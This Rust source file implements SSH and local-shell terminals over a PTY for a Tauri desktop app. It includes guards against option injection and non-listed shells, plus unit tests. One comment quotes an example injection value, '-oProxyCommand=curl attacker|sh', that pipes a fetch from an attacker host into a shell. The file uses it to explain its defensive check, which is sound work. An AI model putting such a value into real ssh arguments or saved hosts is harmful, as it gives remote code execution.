//! SSH terminal over a local PTY. Generic enough to target any SSH host —
//! project remotes, entries from ~/.ssh/config, or ad-hoc saved hosts.
//!
//! `ssh -tt` is spawned inside a PTY pair so the remote shell gets a real TTY
//! (line editing, signals, colors, resize). Bytes are base64-encoded both ways
//! so binary-safe UTF-8 and ANSI escapes pass through untouched.

use base64::{engine::general_purpose::STANDARD as B64, Engine as _};
use parking_lot::Mutex;
use portable_pty::{native_pty_system, CommandBuilder, MasterPty, PtySize};
use serde::Deserialize;
use std::collections::HashMap;
use crate::stream::Coalescer;
use std::io::{Read, Write};
use std::sync::mpsc as std_mpsc;
use std::sync::Arc;
use std::time::{Duration, Instant};
use tauri::{AppHandle, Emitter, State};

#[derive(Debug, Deserialize, Clone)]
pub struct TerminalTarget {
    /// When true, spawn a local shell on this machine instead of SSH'ing.
    /// All ssh-related fields below are ignored; only `initial_cwd` and
    /// (optionally) `shell` are honored.
    #[serde(default)]
    pub local: bool,
    /// Override the local shell. Defaults to $SHELL, then /bin/bash. Must be
    /// listed in /etc/shells. Kept for compatibility; the UI doesn't send it.
    #[serde(default)]
    pub shell: Option<String>,

    /// When set, we invoke `ssh <alias>` and let ~/.ssh/config own everything
    /// (ProxyJump, IdentityFile, User, Port, etc.).
    #[serde(default)]
    pub alias: Option<String>,

    /// Explicit user@host target. Required if `alias` is not set.
    #[serde(default)]
    pub user: Option<String>,
    #[serde(default)]
    pub host: Option<String>,

    #[serde(default)]
    pub port: Option<u16>,
    #[serde(default)]
    pub identity: Option<String>,   // path to private key
    #[serde(default)]
    pub proxy_jump: Option<String>, // user@jumphost
    #[serde(default)]
    pub initial_cwd: Option<String>,

    /// When true, wrap the remote shell in `tmux new -A -s <session>` so it
    /// survives disconnects. Requires tmux on the remote.
    #[serde(default)]
    pub use_tmux: bool,
    /// Tmux session name. Ignored unless `use_tmux` is true.
    #[serde(default)]
    pub tmux_session: Option<String>,
}

impl TerminalTarget {
    /// Build non-interactive ssh args that run `remote_cmd` once and exit —
    /// no -tt (binary-safe stdin), no tmux wrapping. Honors alias/user/host/
    /// port/identity/proxy_jump exactly like the interactive variant so uploads
    /// reach the same host the terminal tab is connected to.
    pub fn to_exec_args(&self, remote_cmd: &str) -> Result<Vec<String>, String> {
        fn reject_option_like(name: &str, v: &str) -> Result<(), String> {
            if v.starts_with('-') {
                return Err(format!("{} must not start with '-' (got {:?})", name, v));
            }
            Ok(())
        }

        let mut args: Vec<String> = crate::ssh::common_options(10);

        if let Some(port) = self.port { args.push("-p".into()); args.push(port.to_string()); }
        if let Some(id) = &self.identity {
            reject_option_like("identity", id)?;
            args.push("-i".into()); args.push(id.clone());
        }
        if let Some(jump) = &self.proxy_jump {
            reject_option_like("proxy_jump", jump)?;
            args.push("-J".into()); args.push(jump.clone());
        }

        let destination = if let Some(alias) = &self.alias {
            reject_option_like("alias", alias)?;
            alias.clone()
        } else {
            let user = self.user.as_deref().ok_or("user or alias required")?;
            let host = self.host.as_deref().ok_or("host or alias required")?;
            reject_option_like("user", user)?;
            reject_option_like("host", host)?;
            format!("{}@{}", user, host)
        };
        args.push("--".into());
        args.push(destination);
        args.push(remote_cmd.to_string());
        Ok(args)
    }

    fn to_ssh_args(&self) -> Result<(Vec<String>, String), String> {
        // Reject caller-controlled values that could slide past as ssh options.
        // A saved host of "-oProxyCommand=curl attacker|sh" would otherwise be
        // interpreted as a flag by ssh's argv parser, yielding RCE.
        fn reject_option_like(name: &str, v: &str) -> Result<(), String> {
            if v.starts_with('-') {
                return Err(format!("{} must not start with '-' (got {:?})", name, v));
            }
            Ok(())
        }

        let mut args: Vec<String> = vec!["-tt".into()];
        args.push("-o".into()); args.push("ServerAliveInterval=30".into());

        if let Some(port) = self.port { args.push("-p".into()); args.push(port.to_string()); }
        if let Some(id) = &self.identity {
            reject_option_like("identity", id)?;
            args.push("-i".into()); args.push(id.clone());
        }
        if let Some(jump) = &self.proxy_jump {
            reject_option_like("proxy_jump", jump)?;
            args.push("-J".into()); args.push(jump.clone());
        }

        let (destination, label) = if let Some(alias) = &self.alias {
            reject_option_like("alias", alias)?;
            (alias.clone(), alias.clone())
        } else {
            let user = self.user.as_deref().ok_or("user or alias required")?;
            let host = self.host.as_deref().ok_or("host or alias required")?;
            reject_option_like("user", user)?;
            reject_option_like("host", host)?;
            let target = format!("{}@{}", user, host);
            (target.clone(), target)
        };
        // `--` separates ssh options from the destination + remote command, so
        // even if a future caller slips in an option-shaped value the parser
        // won't interpret it as a flag.
        args.push("--".into());
        args.push(destination);

        // Inner command that eventually execs the shell.
        let inner = match &self.initial_cwd {
            Some(dir) => format!("cd {} 2>/dev/null; exec $SHELL -l", shell_quote(dir)),
            None => "exec $SHELL -l".to_string(),
        };

        let remote_cmd = if self.use_tmux {
            // Attach to existing session or create one. If tmux is missing, fall
            // back to the plain shell so the user gets a usable terminal with a
            // readable error rather than a blank pane.
            let session = self.tmux_session.as_deref().unwrap_or("bishop");
            let session = sanitize_tmux_session(session);
            format!(
                "if command -v tmux >/dev/null 2>&1; then \
                    tmux new-session -A -s {s} 2>/dev/null || tmux attach -t {s}; \
                 else \
                    echo; echo '[bishop] tmux is not installed on this host — starting a regular shell.'; echo; \
                    {fallback}; \
                 fi",
                s = shell_quote(&session),
                fallback = inner,
            )
        } else {
            inner
        };
        args.push(remote_cmd);

        Ok((args, label))
    }
}

pub struct TerminalSessions {
    inner: Arc<Mutex<HashMap<String, Session>>>,
}

impl Default for TerminalSessions {
    fn default() -> Self { Self { inner: Arc::new(Mutex::new(HashMap::new())) } }
}

struct Session {
    master: Box<dyn MasterPty + Send>,
    /// Input for this session's writer thread. `term_write` only queues
    /// bytes here, so a PTY whose buffer is full blocks its own writer
    /// thread instead of every terminal (the old code wrote while holding
    /// the global sessions lock).
    input: std_mpsc::Sender<Vec<u8>>,
    child: Box<dyn portable_pty::Child + Send + Sync>,
}

/// PTY output: one event per 16 ms or 32 KB, whichever comes first.
const PTY_FLUSH_INTERVAL: Duration = Duration::from_millis(16);
const PTY_MAX_EVENT_BYTES: usize = 32 * 1024;

/// The local shell override must be a login shell listed in /etc/shells.
/// The frontend never sends one; this keeps an injected script from using
/// the field to run an arbitrary program.
fn shell_listed(shell: &str, etc_shells: &str) -> bool {
    etc_shells
        .lines()
        .map(str::trim)
        .filter(|l| !l.is_empty() && !l.starts_with('#'))
        .any(|l| l == shell)
}

fn local_shell(requested: Option<&str>) -> Result<String, String> {
    match requested.filter(|s| !s.is_empty()) {
        Some(shell) => {
            let listed = std::fs::read_to_string("/etc/shells")
                .map(|c| shell_listed(shell, &c))
                .unwrap_or(false);
            if listed {
                Ok(shell.to_string())
            } else {
                Err(format!("{} is not a login shell listed in /etc/shells", shell))
            }
        }
        None => Ok(std::env::var("SHELL").unwrap_or_else(|_| "/bin/bash".to_string())),
    }
}

/// Forward PTY output to `emit` in coalesced batches until `rx` closes.
fn pump_output(rx: std_mpsc::Receiver<Vec<u8>>, mut emit: impl FnMut(Vec<u8>)) {
    let mut co = Coalescer::new(PTY_MAX_EVENT_BYTES, PTY_FLUSH_INTERVAL);
    loop {
        let next = match co.deadline() {
            Some(d) => rx.recv_timeout(d.saturating_duration_since(Instant::now())),
            None => rx.recv().map_err(|_| std_mpsc::RecvTimeoutError::Disconnected),
        };
        match next {
            Ok(chunk) => {
                if let Some(batch) = co.push(&chunk, Instant::now()) {
                    emit(batch);
                }
            }
            Err(std_mpsc::RecvTimeoutError::Timeout) => {
                if let Some(batch) = co.take() {
                    emit(batch);
                }
            }
            Err(std_mpsc::RecvTimeoutError::Disconnected) => break,
        }
    }
    if let Some(batch) = co.take() {
        emit(batch);
    }
}

#[tauri::command]
pub async fn start_terminal(
    app: AppHandle,
    sessions: State<'_, TerminalSessions>,
    target: TerminalTarget,
    cols: u16,
    rows: u16,
    stream_id: Option<String>,
) -> Result<String, String> {
    let stream_id = crate::validate::stream_id(stream_id)?;
    if sessions.inner.lock().contains_key(&stream_id) {
        return Err(format!("stream id {} is already in use", stream_id));
    }

    let mut cmd = if target.local {
        // Local shell — spawn the user's login shell in the requested directory.
        let shell = local_shell(target.shell.as_deref())?;
        let mut c = CommandBuilder::new(&shell);
        c.arg("-l");
        c
    } else {
        let (ssh_args, _label) = target.to_ssh_args()?;
        let mut c = CommandBuilder::new("ssh");
        for a in ssh_args { c.arg(a); }
        c
    };

    // Inherit the parent process environment explicitly — portable-pty starts
    // with an empty env, which strips SSH_AUTH_SOCK, PATH, HOME, etc.
    for (k, v) in std::env::vars() { cmd.env(&k, &v); }
    cmd.env("TERM", "xterm-256color");

    // Starting directory:
    //   - Local: use initial_cwd if given, else HOME
    //   - SSH:   run ssh from HOME so it picks up ~/.ssh correctly
    let cwd = if target.local {
        target.initial_cwd
            .as_ref()
            .map(std::path::PathBuf::from)
            .filter(|p| p.is_dir())
            .or_else(dirs::home_dir)
    } else {
        dirs::home_dir()
    };
    if let Some(p) = cwd { cmd.cwd(p); }

    let pty_system = native_pty_system();
    let pair = pty_system
        .openpty(PtySize { rows: rows.max(1), cols: cols.max(1), pixel_width: 0, pixel_height: 0 })
        .map_err(|e| format!("openpty: {}", e))?;
    let child = pair.slave.spawn_command(cmd).map_err(|e| format!("spawn ssh: {}", e))?;
    // The child holds its own copy of the slave; dropping ours lets the
    // reader see EOF when the child exits.
    drop(pair.slave);
    let mut reader = pair.master.try_clone_reader().map_err(|e| format!("clone reader: {}", e))?;
    let mut writer = pair.master.take_writer().map_err(|e| format!("take writer: {}", e))?;

    let out_event = format!("term:{}:out", stream_id);
    let exit_event = format!("term:{}:exit", stream_id);

    let (input_tx, input_rx) = std_mpsc::channel::<Vec<u8>>();
    std::thread::spawn(move || {
        for bytes in input_rx {
            if writer.write_all(&bytes).and_then(|_| writer.flush()).is_err() {
                break;
            }
        }
    });

    sessions.inner.lock().insert(stream_id.clone(), Session {
        master: pair.master,
        input: input_tx,
        child,
    });

    // Reader thread: blocking PTY reads → channel. Pump thread: coalesces
    // the chunks into events, then reports the exit once output is drained.
    let (out_tx, out_rx) = std_mpsc::channel::<Vec<u8>>();
    std::thread::spawn(move || {
        let mut buf = [0u8; 16 * 1024];
        loop {
            match reader.read(&mut buf) {
                Ok(0) | Err(_) => break,
                Ok(n) => {
                    if out_tx.send(buf[..n].to_vec()).is_err() {
                        break;
                    }
                }
            }
        }
    });

    let app_out = app.clone();
    let sessions_arc = sessions.inner.clone();
    let stream_id_c = stream_id.clone();
    std::thread::spawn(move || {
        pump_output(out_rx, |batch| {
            let _ = app_out.emit(&out_event, B64.encode(&batch));
        });
        // Take the session out under the lock, but wait() outside it.
        let sess = sessions_arc.lock().remove(&stream_id_c);
        let exit_code = sess
            .and_then(|mut s| s.child.wait().ok())
            .and_then(|es| i32::try_from(es.exit_code()).ok());
        let _ = app_out.emit(&exit_event, exit_code.unwrap_or(-1));
    });

    Ok(stream_id)
}

#[tauri::command]
pub async fn term_write(
    sessions: State<'_, TerminalSessions>,
    stream_id: String,
    data: String,
) -> Result<(), String> {
    let bytes = B64.decode(data.as_bytes()).map_err(|e| format!("bad base64: {}", e))?;
    let map = sessions.inner.lock();
    let sess = map.get(&stream_id).ok_or_else(|| "terminal not found".to_string())?;
    sess.input.send(bytes).map_err(|_| "terminal closed".to_string())
}

#[tauri::command]
pub async fn term_resize(
    sessions: State<'_, TerminalSessions>,
    stream_id: String,
    cols: u16,
    rows: u16,
) -> Result<(), String> {
    let map = sessions.inner.lock();
    let sess = map.get(&stream_id).ok_or_else(|| "terminal not found".to_string())?;
    sess.master
        .resize(PtySize { rows: rows.max(1), cols: cols.max(1), pixel_width: 0, pixel_height: 0 })
        .map_err(|e| format!("resize: {}", e))?;
    Ok(())
}

#[tauri::command]
pub async fn term_close(
    sessions: State<'_, TerminalSessions>,
    stream_id: String,
) -> Result<(), String> {
    let sess = sessions.inner.lock().remove(&stream_id);
    if let Some(mut sess) = sess {
        let _ = sess.child.kill();
        // Reap the child so it doesn't linger as a zombie; wait() can block
        // briefly, so do it off the async runtime.
        std::thread::spawn(move || {
            let _ = sess.child.wait();
            drop(sess);
        });
    }
    Ok(())
}

fn shell_quote(s: &str) -> String {
    let escaped = s.replace('\'', "'\\''");
    format!("'{}'", escaped)
}

/// tmux session names can't contain ':' or '.'; keep it to [A-Za-z0-9_-].
fn sanitize_tmux_session(s: &str) -> String {
    let cleaned: String = s.chars()
        .map(|c| if c.is_ascii_alphanumeric() || c == '_' || c == '-' { c } else { '_' })
        .collect();
    let trimmed = cleaned.trim_matches('_');
    if trimmed.is_empty() { "bishop".to_string() } else { trimmed.to_string() }
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn only_listed_shells_are_allowed() {
        let etc = "# List of acceptable shells\n/bin/bash\n/bin/zsh\n  /opt/homebrew/bin/fish  \n";
        assert!(shell_listed("/bin/zsh", etc));
        assert!(shell_listed("/opt/homebrew/bin/fish", etc));
        assert!(!shell_listed("/usr/bin/python3", etc));
        assert!(!shell_listed("# List of acceptable shells", etc));
        assert!(!shell_listed("", etc));
        assert!(local_shell(Some("/tmp/evil.sh")).is_err());
    }

    #[test]
    fn pump_coalesces_and_flushes_at_end() {
        let (tx, rx) = std_mpsc::channel::<Vec<u8>>();
        for _ in 0..100 {
            tx.send(vec![b'x'; 1000]).unwrap();
        }
        tx.send(b"tail".to_vec()).unwrap();
        drop(tx);
        let mut batches: Vec<Vec<u8>> = Vec::new();
        pump_output(rx, |b| batches.push(b));
        let total: usize = batches.iter().map(|b| b.len()).sum();
        assert_eq!(total, 100 * 1000 + 4);
        // 100 KB in ~32 KB events, not 101 events.
        assert!(batches.len() <= 5, "{} batches", batches.len());
        assert!(batches.iter().all(|b| b.len() <= PTY_MAX_EVENT_BYTES + 1000));
        assert!(batches.last().unwrap().ends_with(b"tail"));
    }

    #[test]
    fn pump_flushes_idle_output_promptly() {
        let (tx, rx) = std_mpsc::channel::<Vec<u8>>();
        let (seen_tx, seen_rx) = std_mpsc::channel::<Vec<u8>>();
        let h = std::thread::spawn(move || pump_output(rx, move |b| { let _ = seen_tx.send(b); }));
        tx.send(b"$ ".to_vec()).unwrap();
        // Delivered by the 16 ms deadline even though no more output comes.
        let got = seen_rx.recv_timeout(Duration::from_secs(2)).unwrap();
        assert_eq!(got, b"$ ");
        drop(tx);
        h.join().unwrap();
    }
}
